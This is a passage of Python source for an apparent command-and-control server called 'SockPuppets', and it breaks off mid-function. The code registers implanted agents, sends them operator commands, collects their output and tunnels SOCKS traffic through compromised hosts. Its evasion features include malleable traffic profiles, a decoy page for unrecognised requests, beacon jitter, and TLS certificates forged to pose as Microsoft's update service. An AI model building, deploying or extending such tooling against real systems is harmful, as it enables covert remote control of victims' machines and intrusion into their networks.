#!/usr/bin/env python3
"""
SockPuppets Server
Handles agent connections, command dispatch, and session management
Supports WebSocket, HTTP, and HTTPS transports
"""

import asyncio
import threading
import websockets
import json
import uuid
import base64
import socket
import struct
import zlib
import ssl
import os
from pathlib import Path
from datetime import datetime
from typing import Dict, Set, Optional
import logging
from http.server import HTTPServer, BaseHTTPRequestHandler
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives import hashes

# Optional: malleable C2 profile support
try:
    from evasion.profiles import ProfileParser, ProfileTransformer
    _HAS_PROFILES = True
except ImportError:
    _HAS_PROFILES = False

try:
    from aiohttp import web
    import aiohttp.tcp_helpers
    import aiohttp.web_protocol
    _orig_keepalive = aiohttp.tcp_helpers.tcp_keepalive
    def _safe_keepalive(transport):
        try:
            _orig_keepalive(transport)
        except OSError:
            pass
    aiohttp.tcp_helpers.tcp_keepalive = _safe_keepalive
    aiohttp.web_protocol.tcp_keepalive = _safe_keepalive
except ImportError:
    web = None

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# Suppress noisy websockets logs
logging.getLogger('websockets').setLevel(logging.WARNING)


class EventBus:
    """Thread-safe pub/sub for real-time GUI/TUI events.
    Subscribers may live in different asyncio event loops (e.g. Uvicorn thread),
    so we pair each asyncio.Queue with the loop that created it and use
    call_soon_threadsafe to deliver cross-thread."""

    def __init__(self):
        self._subscribers: list[tuple[asyncio.Queue, asyncio.AbstractEventLoop]] = []
        self._lock = threading.Lock()

    def subscribe(self) -> asyncio.Queue:
        q = asyncio.Queue()
        try:
            loop = asyncio.get_running_loop()
        except RuntimeError:
            loop = asyncio.get_event_loop()
        with self._lock:
            self._subscribers.append((q, loop))
        return q

    def unsubscribe(self, q: asyncio.Queue):
        with self._lock:
            self._subscribers = [(sq, sl) for sq, sl in self._subscribers if sq is not q]

    def emit(self, event: dict):
        event.setdefault("timestamp", datetime.now().isoformat())
        with self._lock:
            subs = list(self._subscribers)
        for q, loop in subs:
            try:
                loop.call_soon_threadsafe(q.put_nowait, event)
            except RuntimeError:
                pass


class Agent:
    """Represents a connected agent"""
    def __init__(self, agent_id: str, metadata: dict, transport_type: str = 'websocket'):
        self.agent_id = agent_id
        self.metadata = metadata
        self.transport_type = transport_type  # 'websocket', 'http', 'https'
        self.websocket = None  # WebSocket connection (if WS transport)
        self.encryption_key = None  # Per-agent encryption key (bytes)
        self.connected_at = datetime.now()
        self.last_seen = datetime.now()
        self.command_queue = asyncio.Queue()
        self.response_queue = asyncio.Queue()
        self.socks_proxy = None
        self.socks_data_queues = {}  # conn_id -> asyncio.Queue
        self.socks_pending_commands = asyncio.Queue()  # SOCKS cmds for HTTP beacon delivery
        self.mode = metadata.get('mode', 'streaming')  # 'beacon' or 'streaming'
        self.beacon_interval = metadata.get('beacon_interval', 60)
        self.beacon_jitter = metadata.get('beacon_jitter', 0)
        self.pending_results = []  # Store results from beacon checkins
        self.command_history = []  # Track commands sent
        self.pending_kill = False
        self._interval_set_by_operator = False
        self._mode_set_by_operator = False
        self.socks_task = None
        self.socks_server_obj = None
        self.command_sender_task = None  # Track send_commands task
        self.c2s_key = None  # Per-agent AES key for client-to-server
        self.s2c_key = None  # Per-agent AES key for server-to-client
        self.http_pending_commands = []  # Commands waiting for HTTP poll pickup
        self.pending_commands = {}  # command_id -> asyncio.Future (for streaming correlation)
        self._cmd_lock = threading.Lock()  # Thread-safe access for HTA handler

    def get_info(self) -> dict:
        info = {
            'id': self.agent_id,
            'hostname': self.metadata.get('hostname', 'Unknown'),
            'username': self.metadata.get('username', 'Unknown'),
            'os': self.metadata.get('os', 'Unknown'),
            'ip': self.metadata.get('ip', 'Unknown'),
            'connected_at': self.connected_at.isoformat(),
            'last_seen': self.last_seen.isoformat(),
            'mode': self.mode,
            'transport': self.transport_type,
            'beacon_interval': self.beacon_interval,
            'beacon_jitter': self.beacon_jitter,
        }
        return info

    def is_http(self) -> bool:
        return self.transport_type in ('http', 'https')


class SockPuppetsServer:
    """Main server class"""
    def __init__(self, encryption_key: str = 'SOCKPUPPETS_KEY_2026'):
        self.encryption_key = encryption_key.encode() if isinstance(encryption_key, str) else encryption_key
        # Per-agent key support: set of all known valid encryption keys
        self.known_keys: set = {self.encryption_key}
        # Derive bootstrap keys for pre-registration messages (directional)
        self.bootstrap_key = HKDF(
            algorithm=hashes.SHA256(), length=32,
            salt=b"sockpuppets-bootstrap", info=b"sockpuppets-c2s"
        ).derive(self.encryption_key)
        self.bootstrap_s2c_key = HKDF(
            algorithm=hashes.SHA256(), length=32,
            salt=b"sockpuppets-bootstrap", info=b"sockpuppets-s2c"
        ).derive(self.encryption_key)
        self.agents: Dict[str, Agent] = {}
        self.active_connections: Set[websockets.WebSocketServerProtocol] = set()
        self.listeners: Dict[str, dict] = {}  # Track active listeners {name: {type, host, port, task, ...}}
        self.streaming_module = self._load_streaming_module()
        self.ws_server = None
        self._keys_file = Path(__file__).parent / '.agent_keys.json'
        self._load_saved_keys()
        # Malleable C2 profile support
        self.profile_name = 'default'
        self.profile = None
        self.events = EventBus()
        self.trusted_redirectors: list[str] = []
        from crypto.handshake import ServerIdentity
        self.identity = ServerIdentity.load()

    def _load_streaming_module(self) -> str:
        """Load and compress streaming module"""
        try:
            module_path = Path(__file__).parent / 'templates' / 'streaming_module.py'
            with open(module_path, 'r') as f:
                module_code = f.read()

            # Compress the module
            compressed = zlib.compress(module_code.encode(), level=9)
            encoded = base64.b64encode(compressed).decode()

            logger.info(f"Loaded streaming module ({len(module_code)} bytes -> {len(compressed)} bytes compressed)")
            return encoded
        except Exception as e:
            logger.error(f"Failed to load streaming module: {e}")
            return ""

    def _session_key(self, key: bytes):
        if not key:
            return None
        for agent in self.agents.values():
            sk = getattr(agent, 'session_key', None)
            if sk and sk == key:
                return sk
        return None

    def simple_encrypt(self, data: str, key: bytes = None) -> str:
        """AES-256-GCM encryption: base64(AES1 + nonce12 + ciphertext + tag16)"""
        key = key or self.encryption_key
        sk = self._session_key(key)
        if sk:
            from crypto.handshake import session_encrypt
            return session_encrypt(sk, data)
        aes_key = self._derive_aes_key(key)
        nonce = os.urandom(12)
        aesgcm = AESGCM(aes_key)
        ct = aesgcm.encrypt(nonce, data.encode('utf-8'), None)
        return base64.b64encode(b'AES1' + nonce + ct).decode()

    def simple_decrypt(self, data: str, key: bytes = None) -> str:
        """AES-256-GCM decryption: expects base64(AES1 + nonce12 + ciphertext + tag16)"""
        key = key or self.encryption_key
        sk = self._session_key(key)
        if sk:
            from crypto.handshake import session_decrypt
            return session_decrypt(sk, data)
        raw = base64.b64decode(data.encode())
        if len(raw) < 32 or raw[:4] != b'AES1':
            raise ValueError("Invalid AES-GCM payload (missing AES1 prefix)")
        nonce = raw[4:16]
        ct = raw[16:]
        aes_key = self._derive_aes_key(key)
        aesgcm = AESGCM(aes_key)
        pt = aesgcm.decrypt(nonce, ct, None)
        return pt.decode('utf-8')

    @staticmethod
    def _derive_aes_key(key: bytes) -> bytes:
        """Derive a 32-byte AES key from the agent key using SHA-256"""
        import hashlib
        return hashlib.sha256(key).digest()

    def derive_agent_keys(self, agent_id: str) -> tuple:
        """Derive per-agent directional AES-256 keys using HKDF-SHA256"""
        salt = agent_id.encode()
        c2s_key = HKDF(
            algorithm=hashes.SHA256(), length=32,
            salt=salt, info=b"sockpuppets-c2s"
        ).derive(self.encryption_key)
        s2c_key = HKDF(
            algorithm=hashes.SHA256(), length=32,
            salt=salt, info=b"sockpuppets-s2c"
        ).derive(self.encryption_key)
        return (c2s_key, s2c_key)

    def try_decrypt(self, data: str) -> tuple:
        """Try session keys, then known keys. Returns (decrypted_str, key_used)."""
        from crypto.handshake import session_decrypt
        for agent in self.agents.values():
            sk = getattr(agent, 'session_key', None)
            if not sk:
                continue
            try:
                result = session_decrypt(sk, data)
                json.loads(result)
                return result, sk
            except Exception:
                continue
        for key in self.known_keys:
            try:
                result = self.simple_decrypt(data, key)
                json.loads(result)
                return result, key
            except Exception:
                continue
        raise ValueError("No known key could decrypt the message")

    def encrypt_for_agent(self, agent_id: str, data: str) -> str:
        """Encrypt data using the agent's specific key"""
        if agent_id in self.agents and self.agents[agent_id].encryption_key:
            return self.simple_encrypt(data, self.agents[agent_id].encryption_key)
        return self.simple_encrypt(data)

    def add_encryption_key(self, key) -> None:
        """Register a new agent encryption key"""
        if isinstance(key, str):
            key = key.encode()
        self.known_keys.add(key)
        self._save_keys()
        logger.info(f"Added encryption key ({len(self.known_keys)} total keys)")

    def _save_keys(self):
        """Persist known keys to disk"""
        try:
            keys_list = [k.decode() if isinstance(k, bytes) else k for k in self.known_keys]
            with open(self._keys_file, 'w') as f:
                json.dump(keys_list, f)
        except Exception as e:
            logger.debug(f"Could not save keys: {e}")

    def _load_saved_keys(self):
        """Load previously saved keys from disk"""
        try:
            if self._keys_file.exists():
                with open(self._keys_file, 'r') as f:
                    keys_list = json.load(f)
                for k in keys_list:
                    self.known_keys.add(k.encode() if isinstance(k, str) else k)
                if len(keys_list) > 1:
                    logger.info(f"Loaded {len(keys_list)} saved encryption keys")
        except Exception as e:
            logger.debug(f"Could not load saved keys: {e}")

    # ──────────────────────────────────────────────
    # TLS Certificate Management
    # ──────────────────────────────────────────────

    def _generate_self_signed_cert(self, cert_path: str, key_path: str):
        """Generate a self-signed TLS certificate"""
        try:
            from cryptography import x509
            from cryptography.x509.oid import NameOID
            from cryptography.hazmat.primitives import hashes, serialization
            from cryptography.hazmat.primitives.asymmetric import rsa
            import datetime as dt

            key = rsa.generate_private_key(public_exponent=65537, key_size=2048)

            subject = issuer = x509.Name([
                x509.NameAttribute(NameOID.COUNTRY_NAME, "US"),
                x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Microsoft Corporation"),
                x509.NameAttribute(NameOID.COMMON_NAME, "update.microsoft.com"),
            ])

            cert = (
                x509.CertificateBuilder()
                .subject_name(subject)
                .issuer_name(issuer)
                .public_key(key.public_key())
                .serial_number(x509.random_serial_number())
                .not_valid_before(dt.datetime.now(dt.timezone.utc))
                .not_valid_after(dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=365))
                .sign(key, hashes.SHA256())
            )

            with open(cert_path, "wb") as f:
                f.write(cert.public_bytes(serialization.Encoding.PEM))

            with open(key_path, "wb") as f:
                f.write(key.private_bytes(
                    serialization.Encoding.PEM,
                    serialization.PrivateFormat.TraditionalOpenSSL,
                    serialization.NoEncryption()
                ))

            logger.info(f"Generated self-signed certificate: {cert_path}")
            return True

        except ImportError:
            # Fallback: use openssl command
            try:
                import subprocess
                subprocess.run([
                    'openssl', 'req', '-x509', '-newkey', 'rsa:2048',
                    '-keyout', key_path, '-out', cert_path,
                    '-days', '365', '-nodes',
                    '-subj', '/CN=update.microsoft.com/O=Microsoft Corporation/C=US'
                ], capture_output=True, check=True)
                logger.info(f"Generated self-signed certificate via openssl: {cert_path}")
                return True
            except (subprocess.CalledProcessError, FileNotFoundError):
                logger.error("Cannot generate TLS cert: install 'cryptography' package or ensure 'openssl' is in PATH")
                return False

    def _get_ssl_context(self, cert_path: Optional[str] = None, key_path: Optional[str] = None) -> Optional[ssl.SSLContext]:
        """Get or create SSL context for HTTPS listener"""
        certs_dir = Path(__file__).parent / 'certs'
        certs_dir.mkdir(exist_ok=True)

        if cert_path and key_path:
            # User-provided certs
            if not Path(cert_path).exists() or not Path(key_path).exists():
                logger.error(f"Certificate files not found: {cert_path}, {key_path}")
                return None
        else:
            # Auto-generate self-signed
            cert_path = str(certs_dir / 'server.pem')
            key_path = str(certs_dir / 'server.key')

            if not Path(cert_path).exists() or not Path(key_path).exists():
                logger.info("Generating self-signed TLS certificate...")
                if not self._generate_self_signed_cert(cert_path, key_path):
                    return None

        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(cert_path, key_path)
        return ctx

    # ──────────────────────────────────────────────
    # Agent Registration (transport-agnostic)
    # ──────────────────────────────────────────────

    def register_agent_common(self, agent_id: str, metadata: dict, transport_type: str) -> Agent:
        """Register a new agent (shared by WS and HTTP handlers)"""
        agent = Agent(agent_id, metadata, transport_type)
        self.agents[agent_id] = agent
        logger.info(f"New agent registered: {agent_id} ({metadata.get('hostname', 'Unknown')}) via {transport_type.upper()}")
        return agent

    async def register_agent(self, websocket, message: dict) -> str:
        """Register a new agent connection (WebSocket)"""
        agent_id = str(uuid.uuid4())[:8]
        metadata = message.get('metadata', {})
        remote_ip = websocket.remote_address[0]
        forwarded_for = None
        if hasattr(websocket, 'request_headers'):
            forwarded_for = websocket.request_headers.get('X-Forwarded-For')
        if forwarded_for and remote_ip in self.trusted_redirectors:
            metadata['ip'] = forwarded_for.split(',')[0].strip()
        else:
            metadata['ip'] = remote_ip

        agent = self.register_agent_common(agent_id, metadata, 'websocket')
        agent.websocket = websocket
        self.active_connections.add(websocket)

        # Derive per-agent directional encryption keys
        agent.c2s_key, agent.s2c_key = self.derive_agent_keys(agent_id)

        self.events.emit({
            "event": "agent_registered",
            "agent": agent.get_info(),
        })
        return agent_id

    # ──────────────────────────────────────────────
    # WebSocket Handler (existing, unchanged logic)
    # ──────────────────────────────────────────────

    async def handle_agent(self, websocket, path=None):
        """Handle individual agent connection (WebSocket)"""
        agent_id = None
        ws_key = None  # Track which key this WS connection uses
        try:
            async for message in websocket:
                try:
                    wire = None
                    if isinstance(message, str) and message.startswith('EPH1.'):
                        from crypto.handshake import ServerIdentity, open_wire
                        if not hasattr(self, 'identity'):
                            self.identity = ServerIdentity.load()
                        keys = [a.session_key for a in self.agents.values() if getattr(a, 'session_key', None)]
                        wire = open_wire(self.identity, message, keys)
                        decrypted = wire.plaintext
                        data = json.loads(decrypted)
                    elif ws_key:
                        try:
                            decrypted = self.simple_decrypt(message, ws_key)
                            data = json.loads(decrypted)
                        except (json.JSONDecodeError, Exception):
                            decrypted, ws_key = self.try_decrypt(message)
                            data = json.loads(decrypted)
                    else:
                        decrypted, ws_key = self.try_decrypt(message)
                        data = json.loads(decrypted)

                    msg_type = data.get('type')

                    if msg_type == 'register':
                        agent_id = await self.register_agent(websocket, data)
                        agent = self.agents[agent_id]
                        agent.encryption_key = ws_key
                        response = {
                            'type': 'registered',
                            'agent_id': agent_id,
                            'status': 'success'
                        }
                        encrypted_response, ws_key = self._seal_reply(response, ws_key, wire, agent_id)
                        await websocket.send(encrypted_response)

                        # Start command handler for this agent
                        agent.command_sender_task = asyncio.create_task(self.send_commands(agent_id))

                    elif msg_type == 'checkin':
                        # Beacon checking in with existing agent_id
                        agent_id = data.get('agent_id')
                        if agent_id and agent_id in self.agents:
                            # Update existing agent's connection
                            agent = self.agents[agent_id]
                            agent.websocket = websocket
                            agent.transport_type = 'websocket'
                            agent.encryption_key = ws_key
                            agent.last_seen = datetime.now()
                            self.active_connections.add(websocket)

                            # Update metadata if provided
                            metadata = data.get('metadata', {})
                            if metadata:
                                if not agent._mode_set_by_operator:
                                    agent.mode = metadata.get('mode', agent.mode)
                                if not agent._interval_set_by_operator:
                                    agent.beacon_interval = metadata.get('beacon_interval', agent.beacon_interval)
                                    agent.beacon_jitter = metadata.get('beacon_jitter', agent.beacon_jitter)

                            # Restart command sender task if it died
                            if agent.command_sender_task is None or agent.command_sender_task.done():
                                logger.debug(f"Restarting command sender task for {agent_id}")
                                agent.command_sender_task = asyncio.create_task(self.send_commands(agent_id))

                            pending_commands = []
                            while not agent.command_queue.empty():
                                try:
                                    cmd = agent.command_queue.get_nowait()
                                    if isinstance(cmd, dict):
                                        pending_commands.append(cmd)
                                    else:
                                        pending_commands.append({
                                            'type': 'command', 'command': cmd,
                                            'timestamp': datetime.now().isoformat()
                                        })
                                except asyncio.QueueEmpty:
                                    break

                            response = {
                                'type': 'checkin_ack',
                                'agent_id': agent_id,
                                'status': 'success',
                                'commands': pending_commands,
                            }
                        else:
                            # Agent ID not found, treat as new registration
                            agent_id = await self.register_agent(websocket, data)
                            response = {
                                'type': 'registered',
                                'agent_id': agent_id,
                                'status': 'success'
                            }
                            agent = self.agents[agent_id]
                            agent.encryption_key = ws_key
                            agent.command_sender_task = asyncio.create_task(self.send_commands(agent_id))

                        encrypted_response, ws_key = self._seal_reply(response, ws_key, wire, agent_id)
                        await websocket.send(encrypted_response)

                    elif msg_type == 'heartbeat':
                        if agent_id and agent_id in self.agents:
                            agent = self.agents[agent_id]
                            agent.last_seen = datetime.now()
                            if agent.command_sender_task is None or agent.command_sender_task.done():
                                agent.command_sender_task = asyncio.create_task(self.send_commands(agent_id))
                            response = {'type': 'heartbeat_ack', 'status': 'alive'}
                            encrypted_response, ws_key = self._seal_reply(response, ws_key, wire, agent_id)
                            await websocket.send(encrypted_response)

                    elif msg_type == 'response':
                        if agent_id and agent_id in self.agents:
                            agent = self.agents[agent_id]
                            output = data.get('output', '')
                            command = data.get('command', '')
                            timestamp = data.get('timestamp', '')

                            if agent.mode == 'beacon':
                                agent.pending_results.append({
                                    'command': command,
                                    'output': output,
                                    'timestamp': timestamp,
                                    'received_at': datetime.now().isoformat()
                                })
                                if len(agent.pending_results) > 500:
                                    agent.pending_results = agent.pending_results[-200:]
                            else:
                                command_id = data.get('command_id', '')
                                if not self._resolve_pending(agent, command_id, output):
                                    try:
                                        agent.response_queue.put_nowait(output)
                                    except asyncio.QueueFull:
                                        pass

                            agent.last_seen = datetime.now()
                            self.events.emit({
                                "event": "agent_result",
                                "agent_id": agent_id,
                                "command": command,
                                "output": output[:500],
                            })
                            logger.debug(f"Result received from {agent_id}: {command[:50]}...")

                    elif msg_type == 'socks_data':
                        if agent_id and agent_id in self.agents:
                            agent = self.agents[agent_id]
                            conn_id = data.get('conn_id', '')
                            socks_payload = data.get('data', b'')
                            if conn_id and conn_id in agent.socks_data_queues:
                                await agent.socks_data_queues[conn_id].put(socks_payload)
                            agent.last_seen = datetime.now()

                    elif msg_type == 'socks_close':
                        if agent_id and agent_id in self.agents:
                            agent = self.agents[agent_id]
                            conn_id = data.get('conn_id', '')
                            if conn_id and conn_id in agent.socks_data_queues:
                                await agent.socks_data_queues[conn_id].put(None)

                    elif msg_type == 'socks_connect_ack':
                        if agent_id and agent_id in self.agents:
                            agent = self.agents[agent_id]
                            conn_id = data.get('conn_id', '')
                            if conn_id and conn_id in agent.socks_data_queues:
                                success = data.get('success', False)
                                await agent.socks_data_queues[conn_id].put(
                                    {'type': 'connect_ack', 'success': success, 'error': data.get('error', '')}
                                )

                    elif msg_type == 'mode_change':
                        if agent_id and agent_id in self.agents:
                            new_mode = data.get('mode', 'streaming')
                            self.agents[agent_id].mode = new_mode
                            self.agents[agent_id].last_seen = datetime.now()
                            logger.info(f"Agent {agent_id} switched to {new_mode} mode")

                    elif msg_type == 'upgrade_failed':
                        if agent_id and agent_id in self.agents:
                            self.agents[agent_id].mode = 'beacon'
                            logger.warning(f"Agent {agent_id} failed to upgrade to WebSocket, continuing HTTP (mode reset to beacon)")

                except json.JSONDecodeError:
                    logger.error("Failed to decode message")
                except Exception as e:
                    logger.error(f"Error processing message: {e}")

        except websockets.exceptions.ConnectionClosed:
            pass
        finally:
            if agent_id and agent_id in self.agents:
                agent = self.agents[agent_id]
                self.active_connections.discard(websocket)
                if agent.mode != 'beacon':
                    self._cleanup_agent_socks(agent)
                if agent.command_sender_task and not agent.command_sender_task.done():
                    agent.command_sender_task.cancel()
                    agent.command_sender_task = None
                self.events.emit({
                    "event": "agent_disconnected",
                    "agent_id": agent_id,
                })

    async def send_commands(self, agent_id: str):
        """Send queued commands to agent (WebSocket transport)"""
        if agent_id not in self.agents:
            return

        agent = self.agents[agent_id]

        # HTTP agents don't use this task — commands are delivered via poll response
        if agent.is_http():
            return

        while True:
            sent = False
            try:
                command = await agent.command_queue.get()

                if isinstance(command, dict):
                    message = command
                    message.setdefault('timestamp', datetime.now().isoformat())
                else:
                    message = {
                        'type': 'command',
                        'command': command,
                        'timestamp': datetime.now().isoformat()
                    }

                encrypted = self.simple_encrypt(json.dumps(message), agent.encryption_key)

                max_retries = 30 if agent.mode == 'beacon' else 1
                sent = False
                for attempt in range(max_retries):
                    try:
                        if agent.websocket in self.active_connections:
                            await agent.websocket.send(encrypted)
                            cmd_desc = command if isinstance(command, str) else command.get('type', 'structured')
                            logger.info(f"Command sent to {agent_id}: {cmd_desc}")
                            sent = True
                            break
                        else:
                            if attempt < max_retries - 1:
                                await asyncio.sleep(1)
                    except websockets.exceptions.ConnectionClosed:
                        if attempt < max_retries - 1:
                            await asyncio.sleep(1)

                if not sent:
                    logger.warning(f"Command delivery failed for {agent_id}, re-queuing")
                    try:
                        agent.command_queue.put_nowait(command)
                    except asyncio.QueueFull:
                        logger.error(f"Command permanently lost for {agent_id}: queue full")
                    await asyncio.sleep(5)

            except asyncio.CancelledError:
                if not sent:
                    try:
                        agent.command_queue.put_nowait(command)
                    except Exception:
                        pass
                raise
            except Exception as e:
                logger.error(f"Error in send_commands for {agent_id}: {e}")
                continue

    # ──────────────────────────────────────────────
    # HTTP/HTTPS Handler (aiohttp)
    # ──────────────────────────────────────────────

    def _create_http_app(self) -> 'web.Application':
        """Create aiohttp application with flexible routing for malleable C2 profiles.
        Accepts any POST/GET path — routes by decrypting payload and inspecting msg type."""
        if web is None:
            raise ImportError("aiohttp is required for HTTP/HTTPS listeners. Install with: pip install aiohttp")

        app = web.Application(client_max_size=16 * 1024 * 1024)
        # Catch-all POST handler — malleable profiles use varying URIs
        app.router.add_post('/{path:.*}', self._http_handle_any_post)
        # Catch-all GET handler for heartbeat and index
        app.router.add_get('/{path:.*}', self._http_handle_any_get)
        return app

    async def _http_handle_any_post(self, request: 'web.Request') -> 'web.Response':
        """Route POST requests by decrypting payload and inspecting message type.
        Supports malleable C2 profiles that use varying URI paths."""
        try:
            body = await request.text()
            if not body.strip():
                return await self._http_handle_index(request)

            if body.startswith('EPH1.'):
                return await self._http_handle_handshake(request, body)
            decrypted, key_used = self.try_decrypt(body)
            data = json.loads(decrypted)
            msg_type = data.get('type', '')

            if msg_type == 'register':
                return await self._http_do_register(request, data, key_used)
            elif msg_type == 'checkin':
                return await self._http_do_checkin(request, data, key_used)
            elif msg_type == 'response':
                return await self._http_do_results(request, data, key_used)
            else:
                return web.Response(status=400)

        except ValueError:
            # Decryption failed — not a C2 message, serve fake page
            return await self._http_handle_index(request)
        except Exception as e:
            import traceback
            logger.error(f"HTTP handler error: {type(e).__name__}: {e}\n{traceback.format_exc()}")
            return web.Response(status=500)

    async def _http_handle_any_get(self, request: 'web.Request') -> 'web.Response':
        """Route GET requests — heartbeat or fake index"""
        agent_id = request.query.get('sid', '')
        if agent_id and agent_id in self.agents:
            return await self._http_handle_heartbeat(request)
        return await self._http_handle_index(request)

    async def _http_handle_handshake(self, request, body: str):
        from crypto.handshake import ServerIdentity, open_wire
        if not hasattr(self, 'identity'):
            self.identity = ServerIdentity.load()
        keys = [a.session_key for a in self.agents.values() if getattr(a, 'session_key', None)]
        wire = open_wire(self.identity, body, keys)
        data = json.loads(wire.plaintext)
        msg_type = data.get('type', '')
        if msg_type == 'register':
            agent_id = str(uuid.uuid4())[:8]
            metadata = data.get('metadata', {})
            metadata['ip'] = request.remote or 'Unknown'
            agent = self.register_agent_common(agent_id, metadata, 'https' if request.secure else 'http')
            response = {'type': 'registered', 'agent_id': agent_id, 'status': 'success'}
        elif msg_type == 'checkin':
            agent_id = data.get('agent_id')
            if not agent_id or agent_id not in self.agents:
                return web.Response(status=404)
            agent = self.agents[agent_id]
            agent.last_seen = datetime.now()
            for result in data.get('results') or []:
                agent.pending_results.append({
                    'command': result.get('command', ''),
                    'output': result.get('output', ''),
                    'timestamp': result.get('timestamp', ''),
                    'received_at': datetime.now().isoformat(),
                })
            commands = []
            while not agent.command_queue.empty():
                try:
                    cmd = agent.command_queue.get_nowait()
                    commands.append(cmd if isinstance(cmd, dict) else {'type': 'command', 'command': cmd})
                except asyncio.QueueEmpty:
                    break
            response = {'type': 'commands', 'commands': commands} if commands else {'type': 'no_commands'}
            if agent.pending_kill and any(c.get('command') == '__kill' for c in commands):
                self._cleanup_agent_socks(agent)
                del self.agents[agent_id]
        else:
            return web.Response(status=400)
        sealed = wire.seal(json.dumps(response, separators=(',', ':')))
        if agent_id in self.agents and wire.session_key:
            self.agents[agent_id].session_key = wire.session_key
            self.agents[agent_id].encryption_key = wire.session_key
        return web.Response(text=sealed, content_type='text/html')

    async def _http_do_register(self, request, data, key_used):
        """Process agent registration from parsed data"""
        agent_id = str(uuid.uuid4())[:8]
        metadata = data.get('metadata', {})
        peername = request.remote
        metadata['ip'] = peername or 'Unknown'
        transport_type = 'https' if request.secure else 'http'
        agent = self.register_agent_common(agent_id, metadata, transport_type)
        agent.encryption_key = key_used
        agent.c2s_key, agent.s2c_key = self.derive_agent_keys(agent_id)

        self.events.emit({
            "event": "agent_registered",
            "agent": agent.get_info(),
        })

        response = {'type': 'registered', 'agent_id': agent_id, 'status': 'success'}
        encrypted_response = self.simple_encrypt(json.dumps(response), key_used)
        return web.Response(text=encrypted_response, content_type='text/html')

    async def _http_do_checkin(self, request, data, key_used):
        """Process agent checkin from parsed data"""
        agent_id = data.get('agent_id')
        if not agent_id:
            return web.Response(status=400)

        if agent_id in self.agents:
            agent = self.agents[agent_id]
            agent.last_seen = datetime.now()
            transport_type = 'https' if request.secure else 'http'
            agent.transport_type = transport_type
            self.events.emit({"event": "agent_checkin", "agent_id": agent_id, "transport": transport_type})
            metadata = data.get('metadata', {})
            if metadata:
                if not agent._mode_set_by_operator:
                    agent.mode = metadata.get('mode', agent.mode)
                if not agent._interval_set_by_operator:
                    agent.beacon_interval = metadata.get('beacon_interval', agent.beacon_interval)
                    agent.beacon_jitter = metadata.get('beacon_jitter', agent.beacon_jitter)
                for field in ('hostname', 'username', 'os'):
                    val = metadata.get(field)
                    if val and agent.metadata.get(field) in (None, 'Unknown', '?', 'rejoined'):
                        agent.metadata[field] = val

            results = data.get('results') or []
            if results:
                logger.info(f"Checkin results from {agent_id}: {len(results)}")
            for result in results:
                # Route SOCKS relay data from beacon results to the appropriate queue
                msg_type = result.get('type', '')
                if msg_type in ('socks_data', 'socks_close', 'socks_connect_ack', 'socks_error'):
                    conn_id = result.get('conn_id', '')
                    logger.info(f"SOCKS result: type={msg_type} conn_id={conn_id} in_queues={conn_id in agent.socks_data_queues} data_len={len(result.get('data',''))}")
                    if conn_id and conn_id in agent.socks_data_queues:
                        if msg_type == 'socks_data':
                            socks_payload = result.get('data', '')
                            asyncio.ensure_future(agent.socks_data_queues[conn_id].put(socks_payload))
                        elif msg_type == 'socks_close':
                            asyncio.ensure_future(agent.socks_data_queues[conn_id].put(None))
                        elif msg_type == 'socks_connect_ack':
                            asyncio.ensure_future(agent.socks_data_queues[conn_id].put(
                                {'type': 'connect_ack', 'success': result.get('success', False)}
                            ))
                        elif msg_type == 'socks_error':
                            asyncio.ensure_future(agent.socks_data_queues[conn_id].put(None))
                    else:
                        logger.warning(f"SOCKS result for unknown conn_id={conn_id} (known: {list(agent.socks_data_queues.keys())})")
                    continue

                output = result.get('output', '')
                command = result.get('command', '')
                timestamp = result.get('timestamp', '')
                if agent.mode == 'beacon':
                    agent.pending_results.append({
                        'command': command, 'output': output,
                        'timestamp': timestamp, 'received_at': datetime.now().isoformat()
                    })
                    if len(agent.pending_results) > 200:
                        agent.pending_results = agent.pending_results[-200:]
                else:
                    cmd_id = result.get('command_id', '')
                    resolved = False
                    if cmd_id and cmd_id in agent.pending_commands:
                        try:
                            agent.pending_commands[cmd_id].set_result(output)
                            del agent.pending_commands[cmd_id]
                            resolved = True
                        except (asyncio.InvalidStateError, KeyError):
                            pass
                    if not resolved:
                        for cid, fut in list(agent.pending_commands.items()):
                            if not fut.done():
                                try:
                                    fut.set_result(output)
                                    del agent.pending_commands[cid]
                                    break
                                except asyncio.InvalidStateError:
                                    pass
                    try:
                        agent.response_queue.put_nowait(output)
                    except asyncio.QueueFull:
                        pass
                if command:
                    shown = output
                    if shown.startswith('HDIMG:') or shown.startswith('FILE:'):
                        shown = f'{shown.split(":", 1)[0]} encrypted-blob {len(output)}'
                    self.events.emit({
                        "event": "agent_result",
                        "agent_id": agent_id,
                        "command": command,
                        "output": shown[:500],
                    })

            commands = []
            if agent.mode == 'beacon':
                while not agent.command_queue.empty():
                    try:
                        cmd = agent.command_queue.get_nowait()
                        if isinstance(cmd, dict):
                            text = cmd.get('command', '')
                            if isinstance(text, dict):
                                text = text.get('command', '')
                            commands.append({
                                'type': 'command',
                                'command': text,
                                'command_id': cmd.get('command_id', ''),
                                'timestamp': cmd.get('timestamp') or datetime.now().isoformat(),
                            })
                        else:
                            commands.append({
                                'type': 'command', 'command': cmd,
                                'timestamp': datetime.now().isoformat()
                            })
                    except asyncio.QueueEmpty:
                        break
            else:
                try:
                    cmd = await asyncio.wait_for(agent.command_queue.get(), timeout=30.0)
                    if isinstance(cmd, dict):
                        commands.append(cmd)
                    else:
                        commands.append({
                            'type': 'command', 'command': cmd,
                            'timestamp': datetime.now().isoformat()
                        })
                except asyncio.TimeoutError:
                    pass

            # Drain queued SOCKS commands for beacon delivery
            if hasattr(agent, 'socks_pending_commands'):
                while not agent.socks_pending_commands.empty():
                    try:
                        socks_cmd = agent.socks_pending_commands.get_nowait()
                        commands.append(socks_cmd)
                    except asyncio.QueueEmpty:
                        break

            response = {'type': 'commands', 'commands': commands} if commands else {'type': 'no_commands'}
            if commands:
                logger.info(f"Delivering {len(commands)} command(s) to {agent_id}")
            reply_key = getattr(agent, 'session_key', None) or key_used
            encrypted_response = self.simple_encrypt(json.dumps(response, separators=(',', ':')), reply_key)

            if agent.pending_kill and any(c.get('command') == '__kill' for c in commands):
